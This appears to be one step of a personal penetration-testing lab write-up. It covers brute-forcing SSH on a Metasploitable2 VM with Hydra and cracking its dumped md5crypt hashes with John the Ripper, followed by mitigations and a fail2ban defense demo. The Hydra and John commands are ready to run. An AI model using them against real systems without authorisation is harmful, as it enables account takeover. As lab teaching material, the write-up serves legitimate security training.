# Step 3 — Password Attacks

**Target:** SSH on `192.168.56.20` only, and the hashes dumped from my own VM in [Step 2](../metasploit/metasploit-guide.md#5-post-exploitation-read-only-on-my-own-vm). No account outside my own lab is touched.

## 1. Brute-force SSH with Hydra
```bash
# Small, realistic wordlists - don't run a huge list against a live service unnecessarily
echo -e "msfadmin\nroot\nuser\nadmin" > users.txt
echo -e "msfadmin\npassword\n123456\ntoor\nletmein" > passwords.txt

hydra -L users.txt -P passwords.txt ssh://192.168.56.20 -t 4 -f
```
Flags: `-L` user list, `-P` password list, `-t 4` limits parallel connections (gentle on an old lab VM), `-f` stop at first success.

*Expected:* Hydra reports a `[22][ssh] host: 192.168.56.20 login: msfadmin password: msfadmin` style success line, since Metasploitable2's `msfadmin` account intentionally uses a weak, documented default password. Verify manually:
```bash
ssh msfadmin@192.168.56.20   # confirm the found credentials actually work
```

## 2. Crack hashes with John the Ripper
Using the `hashdump` output saved in Step 2:
```bash
cat password-attacks/metasploitable2-hashes.txt
# format typically:  username:$1$salt$hash:uid:gid:...
john --format=md5crypt --wordlist=/usr/share/wordlists/rockyou.txt password-attacks/metasploitable2-hashes.txt
john --show password-attacks/metasploitable2-hashes.txt
```
If `rockyou.txt` is compressed, first: `sudo gunzip /usr/share/wordlists/rockyou.txt.gz`. If John can't auto-detect the hash format, check `john --list=formats` and the hash prefix (`$1$` = MD5crypt, `$6$` = SHA-512crypt) to pick `--format` explicitly.

*Expected:* for weak training passwords (`msfadmin`, `password`, etc.), John recovers the plaintext within the wordlist fairly quickly; for anything not in the wordlist it reports "no password hashes left to crack" or similar.

## 3. Why these work here (and often work in the real world)
| Weakness | Why it matters |
|----------|-----------------|
| Default/weak credentials | `msfadmin`/`msfadmin` is a published default for this training VM — real-world defaults left unchanged are one of the most common initial-access vectors |
| No account lockout / rate limiting | Hydra could try thousands of guesses unthrottled on an unprotected SSH server |
| Fast/unsalted or weakly-salted hashing | Lets an attacker who obtains the hash file crack it offline in a wordlist attack |

## 4. Mitigation to demonstrate/describe
* **Strong, unique passwords** and a password manager — eliminates dictionary/default-credential attacks.
* **Account lockout / rate limiting** (e.g. `fail2ban` for SSH) — makes online brute force impractical.
* **SSH key-based auth, password auth disabled** (`PasswordAuthentication no` in `sshd_config`) — removes the brute-forceable surface entirely.
* **MFA** where available.
* **Strong hashing at rest** (bcrypt/Argon2/scrypt, high cost factor) — makes offline cracking far slower even if hashes leak.

### Fail2ban demo (optional, on Kali as a stand-in "server" to show the defense, not on Metasploitable2)
```bash
sudo apt install fail2ban -y
sudo systemctl enable --now fail2ban
sudo fail2ban-client status sshd      # shows the jail watching SSH
```
Repeat the Hydra run against **Kali itself** (`hydra -L users.txt -P passwords.txt ssh://127.0.0.1`) with a deliberately wrong password list, and show the attacking IP getting banned: `sudo fail2ban-client status sshd` lists it under "Banned IP list" after a few failures.

## 5. Evidence
`T4-04-hydra-ssh.png` (successful brute-force line), `T4-05-john-cracking.png` (`--show` output with recovered password), `T4-06-fail2ban-defense.png` (optional — ban in effect).
